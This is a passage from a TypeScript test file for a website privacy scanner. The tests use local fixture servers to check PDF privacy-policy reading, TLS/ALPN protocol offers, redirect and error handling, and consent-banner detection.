    "Privacy Policy. We collect information and use cookies for analytics and advertising. ".repeat(12);
  let policyPdf = policyPdfFixture(policyText);
  const upstream = createServer((request, response) => {
    if (request.url === "/privacy-policy.pdf") {
      response.writeHead(200, {
        "content-length": policyPdf.byteLength,
        "content-type": "application/pdf"
      });
      response.end(policyPdf);
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end('<!doctype html><title>PDF policy</title><a href="/privacy-policy.pdf">Privacy Policy</a>');
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    const read = () => scanSiteWithMeasurement(
      { url: "http://policy-pdf.test/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );

    const { result, measurement: staged } = await read();
    assert.ok(result.privacyPolicy, "the PDF policy produced a stored cross-check summary");
    assert.ok((result.privacyPolicy?.policyTextLength ?? 0) >= 500);
    assert.deepEqual(staged!.measurement.detectors["privacy-policy"], {
      version: "policy-text-cross-check@17",
      status: "complete",
      phaseId: 2
    });
    assert.equal(
      staged!.measurement.qualityFacts.captureLoss.some((loss) => loss.detail === "policy-visit"),
      false
    );
    policyPdf = policyPdfFixture("This brochure covers dining, parking and accommodations for visitors. ".repeat(15));
    const brochure = await read();
    assert.ok(!brochure.result.privacyPolicy);
    assert.notEqual(brochure.measurement.measurement.detectors["privacy-policy"].status, "complete");
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a PDF privacy policy link that redirects or is missing cannot crash the process", { timeout: 40_000 }, async (t) => {
  // destroy() on an undici body nobody read synthesizes RequestAbortedError and
  // emits it as an 'error' event one setImmediate later. With no listener Node
  // escalates that to an uncaughtException, so a policy link that merely
  // answered 302 or 404 exited any plain Node host after the scan itself had
  // already finished; only Next's own catch-all logger kept the container up.
  // Capture the escalation the way the proxy's CONNECT-reset test does.
  const uncaught: Error[] = [];
  const existing = process.listeners("uncaughtException");
  for (const listener of existing) process.off("uncaughtException", listener);
  const capture = (error: Error): void => {
    uncaught.push(error);
  };
  process.on("uncaughtException", capture);
  t.after(() => {
    process.off("uncaughtException", capture);
    for (const listener of existing) process.on("uncaughtException", listener as never);
  });

  const policyPdf = policyPdfFixture(
    "Privacy Policy. We collect information and use cookies for analytics and advertising. ".repeat(12)
  );
  const pdfPaths: string[] = [];
  const upstream = createServer((request, response) => {
    if (request.url?.endsWith(".pdf")) pdfPaths.push(request.url);
    if (request.url === "/privacy-policy.pdf") {
      response.writeHead(302, { location: "/policy-final.pdf" });
      response.end();
      return;
    }
    if (request.url === "/policy-final.pdf") {
      response.writeHead(200, { "content-length": policyPdf.byteLength, "content-type": "application/pdf" });
      response.end(policyPdf);
      return;
    }
    if (request.url === "/missing.pdf") {
      response.writeHead(404, { "content-type": "text/html; charset=utf-8" });
      response.end("<p>not here</p>");
      return;
    }
    const link = request.url === "/missing" ? "/missing.pdf" : "/privacy-policy.pdf";
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html><title>PDF policy</title><a href="${link}">Privacy Policy</a>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    for (const [route, expected] of [
      ["/", { version: "policy-text-cross-check@17", status: "complete", phaseId: 2 }],
      ["/missing", { version: "policy-text-cross-check@17", status: "failed", reason: "load-failed", phaseId: 2 }]
    ] as const) {
      const { measurement: staged } = await scanSiteWithMeasurement(
        { url: `http://policy-pdf-hop.test${route}`, device: "desktop", gpcEnabled: false, consentMode: "observe" },
        {
          publicUrlAlreadyVerified: true,
          verifyPublicUrl: async () => undefined,
          resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
          connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
          resolveCnameChain: async () => []
        }
      );
      assert.deepEqual(staged!.measurement.detectors["privacy-policy"], expected, route);
      // The body's error surfaces a tick after the discard; give it the chance.
      await new Promise((resolve) => setTimeout(resolve, 100));
    }

    assert.deepEqual(pdfPaths, ["/privacy-policy.pdf", "/policy-final.pdf", "/missing.pdf"]);
    assert.deepEqual(
      uncaught.map((error) => `${error.name}: ${error.message}`),
      [],
      "discarding the redirect and error bodies raised no process-level error"
    );
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("an HTTPS PDF privacy policy is requested offering HTTP/1.1 alone", { timeout: 20_000 }, async () => {
  // undici 8 offers h2 in ALPN by default, and through the scan proxy's
  // CONNECT tunnel too. The policy fetch keeps the HTTP/1.1-only offer it made
  // under undici 7, so the site is asked for the same protocol as before. The
  // TLS upstream reads the ClientHello and hangs up: no certificate is needed
  // to see what was offered, and the read then fails as a load failure.
  const offers: string[][] = [];
  const tlsUpstream = createNetServer((socket) => {
    socket.on("error", () => undefined);
    readClientHelloAlpn(socket).then(
      (protocols) => {
        offers.push(protocols);
        socket.destroy();
      },
      () => socket.destroy()
    );
  });
  const upstream = createServer((_request, response) => {
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(
      '<!doctype html><title>PDF policy</title><a href="https://policy-pdf-alpn.test/privacy-policy.pdf">Privacy Policy</a>'
    );
  });
  for (const server of [tlsUpstream, upstream]) {
    await new Promise<void>((resolve, reject) => {
      server.once("error", reject);
      server.listen(0, "127.0.0.1", resolve);
    });
  }
  const tlsAddress = tlsUpstream.address();
  const address = upstream.address();
  assert.ok(tlsAddress && typeof tlsAddress === "object" && address && typeof address === "object");

  try {
    const { measurement: staged } = await scanSiteWithMeasurement(
      { url: "http://policy-pdf-alpn.test/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: (target) =>
          target.protocol === "https:" ? connect(tlsAddress.port, "127.0.0.1") : connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );

    assert.ok(offers.length > 0, "the policy fetch never reached the TLS upstream");
    for (const protocols of offers) assert.deepEqual(protocols, ["http/1.1"]);
    assert.deepEqual(staged!.measurement.detectors["privacy-policy"], {
      version: "policy-text-cross-check@17",
      status: "failed",
      reason: "load-failed",
      phaseId: 2
    });
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
    await new Promise<void>((resolve) => tlsUpstream.close(() => resolve()));
  }
});

test("an HTTPS PDF privacy policy completes over HTTP/1.1 through the scan proxy's tunnel", { timeout: 20_000 }, async () => {
  // Most real policy PDFs are HTTPS, fetched through the ProxyAgent's CONNECT
  // tunnel rather than the plain-HTTP Client the tests above exercise. The
  // upstream offers h2 and http/1.1 with a certificate only this process
  // trusts, so the read completes only if the tunnel verifies the site as its
  // own hostname and then holds the HTTP/1.1 exchange the ALPN test pins.
  const hostname = "policy-pdf-tls.test";
  const siteCertificate = selfSignedTlsCertificate(hostname);
  const policyPdf = policyPdfFixture(
    "Privacy Policy. We collect information and use cookies for analytics and advertising. ".repeat(12)
  );
  const negotiated: Array<string | false> = [];
  const pdfRequests: Array<{ httpVersion: string; url: string | undefined }> = [];
  const tlsSockets = new Set<Socket>();
  const tlsUpstream = createSecureServer(
    { allowHTTP1: true, cert: siteCertificate.cert, key: siteCertificate.key },
    (request, response) => {
      pdfRequests.push({ httpVersion: request.httpVersion, url: request.url });
      response.writeHead(200, { "content-length": policyPdf.byteLength, "content-type": "application/pdf" });
      response.end(policyPdf);
    }
  );
  tlsUpstream.on("connection", (socket: Socket) => {
    tlsSockets.add(socket);
    socket.once("close", () => tlsSockets.delete(socket));
  });
  tlsUpstream.on("secureConnection", (socket) => negotiated.push(socket.alpnProtocol ?? false));
  const upstream = createServer((_request, response) => {
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(
      `<!doctype html><title>PDF policy</title><a href="https://${hostname}/privacy-policy.pdf">Privacy Policy</a>`
    );
  });
  for (const server of [tlsUpstream, upstream]) {
    await new Promise<void>((resolve, reject) => {
      server.once("error", reject);
      server.listen(0, "127.0.0.1", resolve);
    });
  }
  const tlsAddress = tlsUpstream.address();
  const address = upstream.address();
  assert.ok(tlsAddress && typeof tlsAddress === "object" && address && typeof address === "object");
  // Process-wide: every later TLS client in this file would inherit it, so the
  // exact prior list is restored below.
  const defaultCaCertificates = getCACertificates("default");
  setDefaultCACertificates([...defaultCaCertificates, siteCertificate.cert]);

  try {
    const { result, measurement: staged } = await scanSiteWithMeasurement(
      { url: `http://${hostname}/`, device: "desktop", gpcEnabled: false, consentMode: "observe" },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: (target) =>
          target.protocol === "https:" ? connect(tlsAddress.port, "127.0.0.1") : connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );

    assert.deepEqual(staged!.measurement.detectors["privacy-policy"], {
      version: "policy-text-cross-check@17",
      status: "complete",
      phaseId: 2
    });
    assert.ok((result.privacyPolicy?.policyTextLength ?? 0) >= 500, "the PDF body was read and parsed");
    assert.deepEqual(pdfRequests, [{ httpVersion: "1.1", url: "/privacy-policy.pdf" }]);
    assert.deepEqual(negotiated, ["http/1.1"], "the upstream offered h2 and the tunnel agreed to HTTP/1.1");
  } finally {
    setDefaultCACertificates(defaultCaCertificates);
    await closeSharedBrowserForTests();
    for (const socket of tlsSockets) socket.destroy();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
    await new Promise<void>((resolve) => tlsUpstream.close(() => resolve()));
  }
});

/**
 * The ALPN protocols a TLS ClientHello offers, read from its first record
 * (RFC 8446 section 4.1.2, RFC 7301 section 3.1). An empty list means the
 * hello carried no ALPN extension.
 */
function readClientHelloAlpn(socket: Socket): Promise<string[]> {
  return new Promise((resolve, reject) => {
    let buffered = Buffer.alloc(0);
    socket.on("data", (chunk: Buffer) => {
      buffered = Buffer.concat([buffered, chunk]);
      if (buffered.length < 5) return;
      if (buffered[0] !== 0x16) {
        reject(new Error("not a TLS handshake record"));
        return;
      }
      const recordEnd = 5 + buffered.readUInt16BE(3);
      if (buffered.length < recordEnd) return;
      socket.removeAllListeners("data");
      try {
        resolve(alpnFromClientHello(buffered.subarray(5, recordEnd)));
      } catch (error) {
        reject(error);
      }
    });
    socket.once("end", () => reject(new Error("the connection ended before a complete ClientHello")));
  });
}

function alpnFromClientHello(handshake: Buffer): string[] {
  assert.equal(handshake[0], 0x01, "the first handshake message is a ClientHello");
  // type(1) length(3) legacy_version(2) random(32)
  let offset = 1 + 3 + 2 + 32;
  offset += 1 + handshake[offset];
  offset += 2 + handshake.readUInt16BE(offset);
  offset += 1 + handshake[offset];
  const extensionsEnd = offset + 2 + handshake.readUInt16BE(offset);
  offset += 2;
  while (offset + 4 <= extensionsEnd) {
    const type = handshake.readUInt16BE(offset);
    const length = handshake.readUInt16BE(offset + 2);
    offset += 4;
    if (type === 0x0010) {
      const protocols: string[] = [];
      const listEnd = offset + 2 + handshake.readUInt16BE(offset);
      for (let cursor = offset + 2; cursor < listEnd; cursor += 1 + handshake[cursor]) {
        protocols.push(handshake.subarray(cursor + 1, cursor + 1 + handshake[cursor]).toString("latin1"));
      }
      return protocols;
    }
    offset += length;
  }
  return [];
}

/**
 * A self-signed P-256 certificate for one DNS name, valid for an hour either
 * side of now: the minimal X.509 v3 (RFC 5280 section 4.1) a TLS client
 * verifies once the certificate itself is a trusted root.
 */
function selfSignedTlsCertificate(hostname: string): { cert: string; key: string } {
  const der = (tag: number, ...contents: Buffer[]): Buffer => {
    const body = Buffer.concat(contents);
    const lengthBytes: number[] = [];
    for (let remaining = body.length; remaining > 0; remaining >>= 8) lengthBytes.unshift(remaining & 0xff);
    const length = body.length < 0x80 ? [body.length] : [0x80 | lengthBytes.length, ...lengthBytes];
    return Buffer.concat([Buffer.from([tag, ...length]), body]);
  };
  const oid = (dotted: string): Buffer => {
    const [first, second, ...arcs] = dotted.split(".").map(Number);
    const bytes = [40 * first + second];
    for (const arc of arcs) {
      const encoded = [arc & 0x7f];
      for (let remaining = arc >> 7; remaining > 0; remaining >>= 7) encoded.unshift(0x80 | (remaining & 0x7f));
      bytes.push(...encoded);
    }
    return der(0x06, Buffer.from(bytes));
  };
  const utcTime = (date: Date): Buffer =>
    der(0x17, Buffer.from(`${date.toISOString().replace(/[-:T]/g, "").slice(2, 14)}Z`, "latin1"));
  const { privateKey, publicKey } = generateKeyPairSync("ec", { namedCurve: "P-256" });
  const name = der(0x30, der(0x31, der(0x30, oid("2.5.4.3"), der(0x0c, Buffer.from(hostname)))));
  const ecdsaWithSha256 = der(0x30, oid("1.2.840.10045.4.3.2"));
  const now = Date.now();
  const tbsCertificate = der(
    0x30,
    der(0xa0, der(0x02, Buffer.from([2]))),
    der(0x02, Buffer.from([1])),
    ecdsaWithSha256,
    name,
    der(0x30, utcTime(new Date(now - 3_600_000)), utcTime(new Date(now + 3_600_000))),
    name,
    publicKey.export({ type: "spki", format: "der" }),
    der(0xa3, der(0x30, der(0x30, oid("2.5.29.17"), der(0x04, der(0x30, der(0x82, Buffer.from(hostname)))))))
  );
  const certificate = der(
    0x30,
    tbsCertificate,
    ecdsaWithSha256,
    der(0x03, Buffer.from([0]), sign("sha256", tbsCertificate, privateKey))
  );
  return {
    cert: `-----BEGIN CERTIFICATE-----\n${certificate.toString("base64").match(/.{1,64}/g)!.join("\n")}\n-----END CERTIFICATE-----\n`,
    key: privateKey.export({ type: "pkcs8", format: "pem" }).toString()
  };
}

function policyPdfFixture(text: string): Buffer {
  const textCommands = (text.match(/.{1,60}(?:\s|$)/g) ?? [text])
    .map((line) => line.replaceAll("\\", "\\\\").replaceAll("(", "\\(").replaceAll(")", "\\)"))
    .map((line) => `(${line}) Tj\n0 -14 Td`)
    .join("\n");
  const content = `BT\n/F1 12 Tf\n72 720 Td\n${textCommands}\nET\n`;
  const objects = [
    "<< /Type /Catalog /Pages 2 0 R >>",
    "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 4 0 R >> >> /Contents 5 0 R >>",
    "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    `<< /Length ${Buffer.byteLength(content, "latin1")} >>\nstream\n${content}endstream`
  ];
  const parts: Buffer[] = [Buffer.from("%PDF-1.4\n%\xd3\xeb\xe9\xe1\n", "latin1")];
  const offsets = [0];
  let byteLength = parts[0].byteLength;
  objects.forEach((object, index) => {
    offsets.push(byteLength);
    const bytes = Buffer.from(`${index + 1} 0 obj\n${object}\nendobj\n`, "latin1");
    parts.push(bytes);
    byteLength += bytes.byteLength;
  });
  const xrefOffset = byteLength;
  parts.push(
    Buffer.from(
      [
        `xref\n0 ${objects.length + 1}\n`,
        "0000000000 65535 f \n",
        ...offsets.slice(1).map((offset) => `${offset.toString().padStart(10, "0")} 00000 n \n`),
        `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xrefOffset}\n%%EOF\n`
      ].join(""),
      "latin1"
    )
  );
  return Buffer.concat(parts);
}

test("excluded post-consent reload traffic cannot exhaust retained proxy evidence", { timeout: 30_000 }, async () => {
  let documentHits = 0;
  let reloadAssetHits = 0;
  const upstream = createServer((request, response) => {
    if (request.url === "/reload-only.js") {
      reloadAssetHits += 1;
      response.writeHead(200, { "content-type": "application/javascript" });
      response.end("void 0");
      return;
    }

    documentHits += 1;
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html>
      <title>Excluded reload budget fixture</title>
      <script>
        const visit = Number(sessionStorage.getItem("fixture-visits") || "0");
        sessionStorage.setItem("fixture-visits", String(visit + 1));
        const rejected = localStorage.getItem("cmp-choice") === "rejected";
        const tcData = {
          gdprApplies: true,
          eventStatus: rejected ? "tcloaded" : "cmpuishown",
          purpose: {
            consents: rejected ? { "1": false } : {},
            legitimateInterests: rejected ? { "1": false } : {}
          }
        };
        window.__tcfapi = (_command, _version, callback) => callback(tcData, true);
        window.rejectAll = () => {
          localStorage.setItem("cmp-choice", "rejected");
          tcData.eventStatus = "useractioncomplete";
          tcData.purpose = { consents: { "1": false }, legitimateInterests: { "1": false } };
          document.getElementById("consent-banner").hidden = true;
        };
        if (visit > 0) {
          const asset = document.createElement("script");
          asset.src = "/reload-only.js";
          document.head.append(asset);
        }
      </script>
      <div id="consent-banner"><button onclick="rejectAll()">Reject all</button></div>
      <script>if (rejected) document.getElementById("consent-banner").hidden = true;</script>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  try {
    const { result, measurement: staged } = await scanSiteWithMeasurement(
      {
        url: "http://excluded-reload-budget.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "reject-all"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        proxyTransactionLimitForTests: 2,
        resolveCnameChain: async () => []
      }
    );

    assert.equal(result.consentInteraction?.clicked, true);
    assert.equal(documentHits, 2, "the consent verification reload completed");
    assert.equal(reloadAssetHits, 0, "the excluded reload alone reached the proxy transaction cap");
    assert.equal(
      result.warnings.some((warning) => warning.includes("connection and target safety budget")),
      false
    );
    assert.equal(staged!.measurement.qualityFacts.budgetsExhausted.includes("proxy-traffic"), false);
    assert.equal(
      staged!.measurement.qualityFacts.captureLoss.some((loss) => loss.detail === "proxy-traffic"),
      false
    );
  } finally {
    delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a closed Usercentrics root remains clickable under a hostile localStorage getter", { timeout: 20_000 }, async () => {
  let receivedGpcHeader: string | string[] | undefined;
  const upstream = createServer((request, response) => {
    if (request.headers.host?.startsWith("ads.")) {
      response.writeHead(200, { "content-type": "application/javascript" });
      response.end("void 0;");
      return;
    }
    receivedGpcHeader = request.headers["sec-gpc"];
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html>
      <title>Consent boundary fixture</title>
      <body>
      <div id="usercentrics-root"></div>
      <script>
        const realLocalStorage = window.localStorage;
        let localStorageReads = 0;
        Object.defineProperty(window, "localStorage", {
          configurable: true,
          get() {
            localStorageReads += 1;
            if (localStorageReads === 1) throw new Error("synthetic passive snapshot failure");
            return realLocalStorage;
          }
        });
        const consentRoot = document.getElementById("usercentrics-root").attachShadow({ mode: "closed" });
        const accept = document.createElement("button");
        accept.dataset.testid = "uc-accept-all-button";
        accept.textContent = "Accept all";
        accept.addEventListener("click", () => {
          localStorage.setItem("consent-state", "accepted");
          accept.disabled = true;
        });
        consentRoot.append(accept);
      </script>
      <script src="http://ads.example/pixel.js"></script>
      </body>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    const { result, measurement: staged } = await scanSiteWithMeasurement(
      {
        url: "http://consent-boundary.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "accept-all"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => [],
        shieldsBlockingEnabled: true
      }
    );

    assert.equal(result.schemaVersion, 1);
    assert.deepEqual(result.consentInteraction, {
      mode: "accept-all",
      clicked: true,
      cmp: "Usercentrics",
      selector: "[data-testid=uc-accept-all-button]"
    });
    assert.equal(receivedGpcHeader, undefined);
    assert.equal(staged!.evidence.storageFinal.some((entry) => entry.key === "consent-state"), true);
    // The bounded collector reads storage through accessors captured before
    // page script, so the page's throwing window.localStorage getter cannot
    // fail the passive snapshot: no capture loss, and the consent click's
    // write is attributed to the post-click phase as a mutation.
    assert.deepEqual(
      staged!.measurement.qualityFacts.captureLoss.filter((loss) => loss.family === "storage"),
      []
    );
    assert.deepEqual(
      staged!.evidence.storageMutations.map((mutation) => ({
        op: mutation.op,
        area: mutation.entry.area,
        key: mutation.entry.key
      })),
      [{ op: "added", area: "localStorage", key: "consent-state" }]
    );
    // Flag off (the default): consent facts are still recorded for the staged
    // r2 artifact, with zero verification observations and no banner block.
    assert.deepEqual(staged!.consent, {
      interactionAttempted: true,
      controlActivated: true,
      verificationObservations: [],
      cmp: "Usercentrics",
      selector: "[data-testid=uc-accept-all-button]"
    });
    assert.equal(staged!.measurement.phases.some((phase) => phase.kind === "post-choice-reload"), false);
    assert.equal(staged!.measurement.detectors["consent-banner"].status, "complete");
    assert.equal(staged!.verificationFacts.gpc.header, "confirmed-absent");
    assert.ok(
      staged!.verificationFacts.gpc.jsSignal === "confirmed-absent" ||
        staged!.verificationFacts.gpc.jsSignal === "confirmed-false"
    );
    const shields = staged!.verificationFacts.shields;
    assert.equal(shields.engineLoaded, true);
    assert.equal(shields.applied, true);
    assert.ok(shields.requestsEvaluated > 0);
    assert.ok(shields.requestsMatched > 0);
    assert.ok(shields.requestsActuallyBlocked > 0);
    assert.ok(shields.requestsActuallyBlocked <= shields.requestsMatched);
    assert.ok(shields.requestsMatched <= shields.requestsEvaluated);
    assert.equal(staged!.evidence.requests.some((request) => request.blockedByShields === true), false);
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("observe-mode consent timeout anchors detector and loss to the passive phase", { timeout: 30_000 }, async () => {
  const controls = Array.from(
    { length: 30_000 },
    (_, index) => `<button data-fixture="${index}">ordinary control</button>`
  ).join("");
  const upstream = createServer((_request, response) => {
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(
      `<!doctype html><title>Consent visibility timeout fixture</title>${controls}`
    );
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  try {
    const envelope = await scanSiteWithMeasurement(
      {
        url: "http://consent-timeout.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "observe"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [
          { address: "93.184.216.34", family: 4 }
        ],
        connectProxyUpstreamForTests: () =>
          connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => [],
        consentVisibilityProbeTimeoutMsForTests: 1
      }
    );

    const staged = envelope.measurement;
    const passivePhase = staged.measurement.phases.find(
      (phase) => phase.kind === "passive-load"
    );
    assert.ok(passivePhase);
    assert.deepEqual(staged.measurement.detectors["consent-banner"], {
      version: "consent-control-and-state@6",
      status: "skipped",
      reason: "budget-unavailable",
      phaseId: passivePhase.phaseId
    });
    assert.deepEqual(
      staged.measurement.qualityFacts.captureLoss.find(
        (loss) =>
          loss.family === "detector-output" &&
          loss.detail === "consent-banner"
      ),
      {
        family: "detector-output",
        phaseId: passivePhase.phaseId,
        kind: "cap",
        count: 1,
        detail: "consent-banner"
      }
    );
    assert.equal(consentBannerObserveCalibrationFact(envelope), undefined);
    // v1 has no detector ledger: the observe line is its record that r2
    // withholds the consent-banner claim here.
    // (The fixture's .test host has no registrable domain, so no r2 report
    // is built here; the skip withholds the claim on r2 by its status.)
    assert.equal(envelope.result.warnings.includes(CONSENT_BANNER_CHECK_INCOMPLETE_WARNING), true);
    const v1Report = redactScanResultV1(envelope.result).report;
    assert.equal(v1Report.warnings.includes(CONSENT_BANNER_CHECK_INCOMPLETE_WARNING), true);
    assert.equal(buildReportFacts(viewFromV1Report(v1Report)).display.claims["consent-banner"].allowed, false);
  } finally {
    delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("observe-mode verification sees a closed Usercentrics root without invoking page-owned geometry", { timeout: 20_000 }, async () => {
  let closedRootProbeRequests = 0;
  let clickRequests = 0;
  const upstream = createServer((request, response) => {
    if (request.url === "/closed-root-probed") {
      closedRootProbeRequests += 1;
      response.writeHead(204);
      response.end();
      return;
    }
    if (request.url === "/must-not-click") {
      clickRequests += 1;
      response.writeHead(204);
      response.end();
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html>
      <title>Closed consent observation fixture</title>
      <div id="usercentrics-root"></div>
      <script>
        const root = document.getElementById("usercentrics-root").attachShadow({ mode: "closed" });
        const accept = document.createElement("button");
        accept.dataset.testid = "uc-accept-all-button";
        accept.textContent = "Accept all";
        accept.getBoundingClientRect = () => {
          fetch("/closed-root-probed").catch(() => {});
          return { x: 0, y: 0, top: 0, left: 0, right: 120, bottom: 24, width: 120, height: 24, toJSON() {} };
        };
        accept.addEventListener("click", () => fetch("/must-not-click").catch(() => {}));
        root.append(accept);
      </script>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  try {
    const envelope = await scanSiteWithMeasurement(
      {
        url: "http://closed-consent-observe.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "observe"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );

    const { result, measurement: staged } = envelope;
    assert.equal(result.consentInteraction, undefined);
    assert.equal(closedRootProbeRequests, 0, "trusted geometry must bypass the element's own override");
    assert.equal(clickRequests, 0);
    assert.equal(staged?.measurement.detectors["consent-banner"].status, "complete");
    const passivePhase = staged.measurement.phases.find(
      (phase) => phase.kind === "passive-load"
    );
    assert.ok(passivePhase);
    assert.deepEqual(consentBannerObserveCalibrationFact(envelope), {
      detector: "consent-banner",
      method: "banner-visibility@1",
      phaseId: passivePhase.phaseId,
      outcome: "complete",
      visible: true
    });
  } finally {
    delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("observe-mode verification retains a fully covered no-banner result", { timeout: 20_000 }, async () => {
  const upstream = createServer((_request, response) => {
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end("<!doctype html><title>No consent banner fixture</title>");
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  try {
    const envelope = await scanSiteWithMeasurement(
      {
        url: "http://no-consent-banner.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "observe"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [
          { address: "93.184.216.34", family: 4 }
        ],
        connectProxyUpstreamForTests: () =>
          connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );
    const passivePhase = envelope.measurement.measurement.phases.find(
      (phase) => phase.kind === "passive-load"
    );
    assert.ok(passivePhase);
    assert.deepEqual(consentBannerObserveCalibrationFact(envelope), {
      detector: "consent-banner",
      method: "banner-visibility@1",
      phaseId: passivePhase.phaseId,
      outcome: "complete",
      visible: false
    });
  } finally {
    delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("scanSite verifies a consent click end to end when the verification flag is on", { timeout: 30_000 }, async () => {
  const assetHits: string[] = [];
  const upstream = createServer((request, response) => {
    if (request.url === "/asset.js") {
      assetHits.push(request.headers.host ?? "");
      response.writeHead(200, { "content-type": "application/javascript" });
      response.end("void 0;");
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html>
      <title>Consent verification fixture</title>
      <script>
        const rejected = localStorage.getItem("cmp-choice") === "rejected";
        const tcData = {
          gdprApplies: true,
          eventStatus: rejected ? "tcloaded" : "cmpuishown",
          purpose: {
            consents: rejected ? { "1": false, "2": false } : {},
            legitimateInterests: rejected ? { "1": false, "2": false } : {}
          }
        };
        window.__tcfapi = (command, version, callback) => callback(tcData, true);
        window.registerRejection = () => {
          localStorage.setItem("cmp-choice", "rejected");
          tcData.eventStatus = "useractioncomplete";
          tcData.purpose = {
            consents: { "1": false, "2": false },
            legitimateInterests: { "1": false, "2": false }
